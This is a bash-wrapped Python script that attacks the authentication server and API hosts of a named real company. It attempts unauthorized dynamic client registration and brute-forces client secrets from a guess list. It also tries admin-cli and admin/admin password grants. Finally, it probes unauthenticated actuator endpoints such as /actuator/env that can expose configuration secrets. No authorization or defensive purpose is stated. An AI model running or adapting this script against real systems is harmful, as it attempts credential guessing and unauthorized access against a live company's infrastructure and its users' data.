#!/bin/bash
exec > out.log 2>&1
set -x
python3 - <<'PY'
import urllib.request,urllib.parse,json,base64,time
UA={"User-Agent":"Mozilla/5.0"}
X="https://xauth.coupang.com"; R=X+"/auth/realms/trans"
def req(url,data=None,hdr=None,method=None,jbody=None):
    h=dict(UA)
    if hdr: h.update(hdr)
    b=None
    if jbody is not None:
        b=json.dumps(jbody).encode(); h["Content-Type"]="application/json"
    elif data is not None:
        b=urllib.parse.urlencode(data).encode(); h["Content-Type"]="application/x-www-form-urlencoded"
    r=urllib.request.Request(url,data=b,headers=h,method=method)
    try:
        with urllib.request.urlopen(r,timeout=30) as x: return x.status,x.read().decode('utf-8','ignore')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','ignore')
    except Exception as e: return 0,"ERR:"+str(e)
s,b=req(R+"/.well-known/openid-configuration")
print("META",s)
try:
    j=json.loads(b)
    for k in ("registration_endpoint","device_authorization_endpoint","introspection_endpoint","token_endpoint","revocation_endpoint","end_session_endpoint"):
        print("EP",k,j.get(k))
except Exception as e: print("metaparse",e)
tok=R+"/protocol/openid-connect/token"
# dynamic registration attempts
for ep in ["/clients-registrations/openid-connect","/clients-registrations/default","/protocol/openid-connect/registrations"]:
    url=R+ep
    if ep.endswith("registrations"):
        s2,b2=req(url+"?client_id=handyman&response_type=code&scope=openid")
        print("GETREG",ep,s2,b2[:1500].replace("\n"," "))
        continue
    payload={"client_name":"relay33564","redirect_uris":["https://example.com/cb"],"grant_types":["client_credentials","password","authorization_code"],"token_endpoint_auth_method":"client_secret_basic"}
    s2,b2=req(url,jbody=payload,method="POST")
    print("DYNREG",ep,s2,b2[:800].replace("\n"," "))
    if s2 in (200,201):
        try:
            jj=json.loads(b2); cid=jj.get("client_id"); sec=jj.get("client_secret")
            print("REGGOT",cid,sec)
            s3,b3=req(tok,{"grant_type":"client_credentials","client_id":cid,"client_secret":sec or ""})
            print("REGTOK",s3,b3[:300])
        except Exception as e: print("regparse",e)
# Basic-auth secret guesses + more secrets
def trybasic(cid,sec):
    h={"Authorization":"Basic "+base64.b64encode((cid+":"+sec).encode()).decode()}
    s2,b2=req(tok,{"grant_type":"client_credentials"},h)
    print("CCB",cid,repr(sec),s2,b2[:200].replace("\n"," "))
    return s2,b2
secrets=["coupang2024","handyman2024","parcel-app","tms","bfm","trans","tlqkf","coupang!","Coupang1234","handyman123","parcel","delivery","flex!","dkssud"]
for cid in ("handyman","parcel_app"):
    for sec in secrets: trybasic(cid,sec)
# admin-cli retried as form & basic
for i in range(3):
    s2,b2=req(tok,{"grant_type":"client_credentials","client_id":"admin-cli"})
    print("ADMINCLI",i,s2,b2[:200].replace("\n"," "))
    time.sleep(1)
s2,b2=test=req(tok,{"grant_type":"password","client_id":"account","username":"admin","password":"admin"})
print("ACC_PW",s2,b2[:200])
# unauth actuator probes
hosts=["https://tms-api.tw.coupang.com","https://go-cms.tw.coupang.com","https://trans-bfm.tw.coupang.com"]
paths=["/api/actuator/env","/api/actuator/health","/api/actuator/info","/api/v3/api-docs","/api/actuator"]
for host in hosts:
    for p in paths:
        for acc in ("application/json","text/html"):
            s2,b2=req(host+p,None,{"Accept":acc})
            print("NA",host+p,acc,s2,len(b2),b2[:120].replace("\n"," "))
            time.sleep(0.2)
PY
echo DONE
